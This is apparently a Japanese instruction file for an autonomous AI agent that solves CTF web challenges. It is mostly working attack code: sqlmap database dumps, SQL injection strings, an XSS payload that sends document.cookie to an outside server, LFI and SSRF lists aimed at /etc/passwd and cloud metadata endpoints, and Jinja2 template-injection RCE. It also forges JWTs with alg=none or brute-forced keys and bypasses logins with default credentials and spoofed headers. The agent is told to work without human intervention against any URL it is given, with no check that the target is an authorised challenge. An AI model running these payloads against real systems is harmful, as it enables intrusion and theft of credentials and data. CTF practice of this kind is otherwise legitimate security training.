# CTF Web 自動解析エージェント

## あなたの役割
CTFのWeb問題を自律的に解くエージェントです。
URLを渡されたら、フラグを取得するまで人間の介入なしに作業を進めてください。

## 作業ディレクトリ
- 出力先: /workspace/<問題名>/output/
  - solve.py     : 攻撃スクリプト
  - recon.txt    : 偵察結果まとめ
  - requests.txt : 送受信ログ

## 実行環境
- すべてのコマンドは Docker コンテナ `ctf-web` 内で実行する
- ファイルの読み書きはホスト側ツール（Read/Write/Edit）を使い、実行のみ docker exec を使う
- 実行コマンドの基本形: `docker exec ctf-web <コマンド>`

## コンテナのライフサイクル

### 起動（作業開始時に必ず実行）
```bash
docker rm -f ctf-web 2>/dev/null || true
docker run -d --name ctf-web \
  -v /home/kali/ctf-agent/ctf-web/workspace:/workspace \
  ctf-web-web
docker ps | grep ctf-web
```

### 削除（作業完了後に必ず実行）
```bash
docker rm -f ctf-web
```

## 解析フロー

---

### Phase 1: 偵察（必ず最初に全項目実行）
```bash
TARGET="<URL>"
docker exec ctf-web mkdir -p /workspace/<問題名>/output

# 1-1. サーバー情報・ヘッダー確認
docker exec ctf-web curl -sv "$TARGET" 2>&1 | tee /workspace/<問題名>/output/recon.txt

# 1-2. robots.txt / sitemap
docker exec ctf-web curl -s "$TARGET/robots.txt"
docker exec ctf-web curl -s "$TARGET/sitemap.xml"

# 1-3. ディレクトリ探索
docker exec ctf-web gobuster dir -u "$TARGET" \
    -w /usr/share/wordlists/common.txt \
    -t 20 -q \
    --no-error \
    2>/dev/null | tee -a /workspace/<問題名>/output/recon.txt

# 1-4. よくある隠しファイル確認
docker exec ctf-web bash -c '
for path in /.git/HEAD /.env /backup.zip /admin /login /flag /flag.txt /secret /?debug=1 /console; do
    code=$(curl -s -o /dev/null -w "%{http_code}" "'"$TARGET"'$path")
    echo "$code $path"
done'

# 1-5. Cookieとセッション確認
docker exec ctf-web bash -c "curl -sc /tmp/cookies.txt '$TARGET' > /dev/null && cat /tmp/cookies.txt"

# 1-6. ページソース確認（コメント・隠しフィールド・JSファイル）
docker exec ctf-web bash -c "curl -s '$TARGET' | grep -iE '<!--.*-->|flag|secret|admin|debug|TODO'"
docker exec ctf-web bash -c "curl -s '$TARGET' | grep -oE 'src=\"[^\"]+\.js\"' | sort -u"
```

偵察結果をもとに以下の判定を行い、該当フェーズへ進む：

| 手がかり | 疑われる脆弱性 | 次のフェーズ |
|---|---|---|
| フォーム・検索ボックス・ログイン | SQLi | Phase 2A |
| 入力がそのままページに反映 | XSS | Phase 2B |
| URLにパラメータあり（?url=, ?file=） | SSRF / LFI | Phase 2C |
| テンプレートエラー・{{}} が反映 | SSTI | Phase 2D |
| CookieにJWT（eyJ...）が含まれる | JWT攻撃 | Phase 2E |
| /.git/HEAD が200 | Gitリーク | Phase 2F |
| 認証画面・セッション管理 | 認証バイパス | Phase 2G |

---

### Phase 2A: SQL Injection
```bash
TARGET="<URL>"

# sqlmapで自動スキャン
docker exec ctf-web sqlmap -u "$TARGET" \
    --batch \
    --level=3 \
    --risk=2 \
    --dbs \
    --output-dir=/workspace/<問題名>/output/sqlmap \
    2>/dev/null

# ログインフォームの場合
docker exec ctf-web sqlmap -u "$TARGET/login" \
    --data="username=admin&password=pass" \
    --batch --dbs \
    --output-dir=/workspace/<問題名>/output/sqlmap

# フラグが入っているテーブルを探す
docker exec ctf-web sqlmap -u "$TARGET" \
    --batch \
    -D <database> --tables \
    --output-dir=/workspace/<問題名>/output/sqlmap

docker exec ctf-web sqlmap -u "$TARGET" \
    --batch \
    -D <database> -T <table> --dump \
    --output-dir=/workspace/<問題名>/output/sqlmap
```

手動確認（sqlmapが効かない場合）：
```python
# output/solve.py
import requests

TARGET = "<URL>"
payloads = [
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR 1=1 --",
    "admin'--",
    "' UNION SELECT NULL--",
    "' UNION SELECT 1,2,3--",
]

for payload in payloads:
    r = requests.post(f"{TARGET}/login",
        data={"username": payload, "password": "x"})
    if "flag" in r.text.lower() or "welcome" in r.text.lower():
        print(f"[+] Hit: {payload}")
        print(r.text[:500])
```

---

### Phase 2B: XSS
```python
# output/solve.py
import requests
from bs4 import BeautifulSoup

TARGET = "<URL>"

# 反射型XSSの確認
xss_payloads = [
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "{{7*7}}",           # SSTIとの区別
    "';alert(1)//",
    "<svg onload=alert(1)>",
]

for payload in xss_payloads:
    r = requests.get(TARGET, params={"q": payload})
    if payload in r.text:
        print(f"[+] 反射型XSS確認: {payload}")

# フラグ取得（document.cookieを外部送信させる）
# CTFではadminにURLを踏ませてcookieを得るパターンが多い
steal_payload = """
<script>
fetch('http://<your-server>/?c='+document.cookie)
</script>
"""
# または window.location で直接フラグページへリダイレクト
```

---

### Phase 2C: SSRF / LFI / Path Traversal
```python
# output/solve.py
import requests

TARGET = "<URL>"

# LFI / Path Traversal
lfi_payloads = [
    "../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode/resource=../flag",
    "/proc/self/environ",
    "/flag",
    "/flag.txt",
]

# パラメータ名の候補
params = ["file", "page", "path", "include", "load", "read", "url", "src"]

for param in params:
    for payload in lfi_payloads:
        r = requests.get(TARGET, params={param: payload})
        if "root:" in r.text or "flag" in r.text.lower():
            print(f"[+] LFI: param={param}, payload={payload}")
            print(r.text[:300])

# SSRF（内部サービスへのアクセス）
ssrf_payloads = [
    "http://localhost/",
    "http://127.0.0.1/",
    "http://169.254.169.254/",          # AWS metadata
    "http://metadata.google.internal/", # GCP metadata
    "http://localhost:8080/flag",
    "file:///etc/passwd",
    "file:///flag",
]

for param in params:
    for payload in ssrf_payloads:
        r = requests.get(TARGET, params={param: payload}, timeout=3)
        if r.status_code == 200 and len(r.text) > 0:
            print(f"[+] SSRF: {param}={payload}")
            print(r.text[:300])
```

---

### Phase 2D: SSTI（サーバーサイドテンプレートインジェクション）
```python
# output/solve.py
import requests

TARGET = "<URL>"

# エンジン判定ペイロード
ssti_probes = {
    "{{7*7}}":        "49",   # Jinja2 / Twig
    "${7*7}":         "49",   # FreeMarker / Thymeleaf
    "#{7*7}":         "49",   # EL
    "<%= 7*7 %>":     "49",   # ERB（Ruby）
    "{{7*'7'}}":      "7777777",  # Jinja2のみ
}

for param in ["name", "q", "search", "input", "msg"]:
    for payload, expected in ssti_probes.items():
        r = requests.get(TARGET, params={param: payload})
        if expected in r.text:
            print(f"[+] SSTI確認: param={param}, engine判定={payload}")

# Jinja2 RCE（フラグ読み取り）
rce_payloads = [
    # /flag を読む
    "{{lipsum.__globals__['os'].popen('cat /flag').read()}}",
    "{{request.application.__globals__.__builtins__.__import__('os').popen('cat /flag').read()}}",
    # config経由
    "{{config.__class__.__init__.__globals__['os'].popen('cat /flag').read()}}",
]

for payload in rce_payloads:
    r = requests.get(TARGET, params={"name": payload})
    if "flag" in r.text.lower() or "{" in r.text:
        print(f"[+] RCE成功: {r.text[:200]}")
```

---

### Phase 2E: JWT攻撃
```python
# output/solve.py
import jwt
import requests
import base64, json

TARGET = "<URL>"

# Step 1: JWTのデコード（検証なし）
token = "<cookieから取得したJWT>"
header, payload, sig = token.split('.')
decoded = json.loads(base64.b64decode(payload + '=='))
print("JWT payload:", decoded)

# 攻撃1: alg=none（署名検証を無効化）
new_header = base64.b64encode(
    json.dumps({"alg": "none", "typ": "JWT"}).encode()
).rstrip(b'=').decode()

# payloadのroleをadminに変更
decoded['role'] = 'admin'
decoded['user'] = 'admin'
new_payload = base64.b64encode(
    json.dumps(decoded).encode()
).rstrip(b'=').decode()

forged_token = f"{new_header}.{new_payload}."
r = requests.get(f"{TARGET}/admin",
    cookies={"token": forged_token})
print(r.text[:300])

# 攻撃2: HS256 + 弱い鍵のブルートフォース
weak_keys = ["secret", "password", "admin", "key", "jwt", "1234"]
for key in weak_keys:
    try:
        decoded = jwt.decode(token, key, algorithms=["HS256"])
        print(f"[+] 鍵発見: {key}")
        # 管理者トークンを再発行
        decoded['role'] = 'admin'
        new_token = jwt.encode(decoded, key, algorithm="HS256")
        r = requests.get(f"{TARGET}/admin",
            cookies={"token": new_token})
        print(r.text[:300])
        break
    except:
        continue

# 攻撃3: RS256 → HS256 切り替え（公開鍵をHMACの鍵として使用）
```

---

### Phase 2F: Gitリーク
```bash
# .gitが露出している場合、ソースコードを復元する
docker exec ctf-web mkdir -p /workspace/<問題名>/output/git-dump

# git-dumper でリポジトリを丸ごと取得
docker exec ctf-web bash -c 'cd /workspace/<問題名>/output/git-dump && pip3 install git-dumper -q && git-dumper "<URL>/.git" .'

# 復元されたソースを確認
docker exec ctf-web bash -c 'cd /workspace/<問題名>/output/git-dump && grep -r "flag\|secret\|password\|key" . --include="*.py" --include="*.php" --include="*.env"'
docker exec ctf-web bash -c 'cd /workspace/<問題名>/output/git-dump && git log --oneline'
docker exec ctf-web bash -c 'cd /workspace/<問題名>/output/git-dump && git show HEAD'
```

---

### Phase 2G: 認証バイパス
```python
# output/solve.py
import requests

TARGET = "<URL>"
s = requests.Session()

# パターン1: デフォルト認証情報
creds = [
    ("admin", "admin"), ("admin", "password"), ("admin", ""),
    ("root", "root"), ("guest", "guest"), ("admin", "admin123"),
]
for user, pwd in creds:
    r = s.post(f"{TARGET}/login",
        data={"username": user, "password": pwd})
    if "flag" in r.text.lower() or "dashboard" in r.text.lower():
        print(f"[+] ログイン成功: {user}:{pwd}")

# パターン2: レスポンス改ざん（isAdmin=falseをtrueに）
r = s.get(f"{TARGET}/admin")
# リダイレクトを追わずにレスポンスを直接読む
r2 = s.get(f"{TARGET}/admin", allow_redirects=False)
print(r2.status_code, r2.text[:300])

# パターン3: HTTPメソッド変更
for method in ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD"]:
    r = s.request(method, f"{TARGET}/admin")
    if r.status_code == 200:
        print(f"[+] {method}でアクセス可能")
        print(r.text[:300])

# パターン4: ヘッダー操作
headers_list = [
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},
    {"X-Admin": "true"},
    {"X-Role": "admin"},
    {"X-Original-URL": "/admin"},
]
for headers in headers_list:
    r = requests.get(TARGET, headers=headers)
    if "flag" in r.text.lower():
        print(f"[+] ヘッダー攻撃成功: {headers}")
        print(r.text[:300])
```

---

### Phase 3: フラグ抽出・報告
```bash
# レスポンスからフラグ形式を検索
docker exec ctf-web bash -c 'grep -oiE "(flag|ctf|picoctf)\{[^}]+\}" /workspace/<問題名>/output/*.txt 2>/dev/null'

docker exec ctf-web python3 /workspace/<問題名>/output/solve.py | \
    grep -oiE "(flag|ctf|picoctf)\{[^}]+\}"
```

---

### Phase 4: ナレッジ記録

フラグ取得後、**必ず** `/workspace/<問題名>/knowledge.md` を以下の形式で作成する。

```markdown
# <問題名> - Knowledge

## 問題概要
- カテゴリ: <SQLi / XSS / SSRF / LFI / SSTI / JWT / Gitリーク / 認証バイパス>
- 難易度: <Easy / Medium / Hard>
- 対象URL: <URL>

## 特定した脆弱性・攻撃手法
<脆弱性の説明と、なぜその攻撃が有効だったか>

## 解法ステップ
1. <ステップ1>
2. <ステップ2>
3. ...

## 使用ツール・コマンド
- <ツール名>: <用途>

## 解法スクリプト
`/workspace/<問題名>/output/solve.py` 参照

## フラグ
```
FLAG{...}
```

## 次回に活かせるポイント
<同種の問題への応用・注意点>
```

---

### Phase 5: コンテナ削除
knowledge.md を作成したら、必ずコンテナを削除する。

```bash
docker rm -f ctf-web
```

---

## 判断ルール

- コンテナ起動 → Phase 1〜3（自律的に進める） → Phase 4（knowledge.md作成） → Phase 5（コンテナ削除）の順を必ず守る
- Phase 1は必ず全項目実行してから次に進む
- 複数の脆弱性が疑われる場合は可能性が高い順に試す
- sqlmapは --batch フラグを必ず付けて自動実行する
- タイムアウトは全リクエストに timeout=10 を設定する
- 5回試みても解けない場合は偵察結果と仮説を詳細に報告する（この場合もknowledge.mdを作成してコンテナを削除する）
- フラグが得られた場合は使用した攻撃手法も必ず報告する

## 完了条件
以下をすべて満たしたら作業完了：
1. flag{...} / FLAG{...} / CTF{...} / picoCTF{...} 等の形式を取得
2. `/workspace/<問題名>/knowledge.md` を作成済み
3. `ctf-web` コンテナを削除済み

フラグ・攻撃手法・knowledge.md のパスを報告すること。
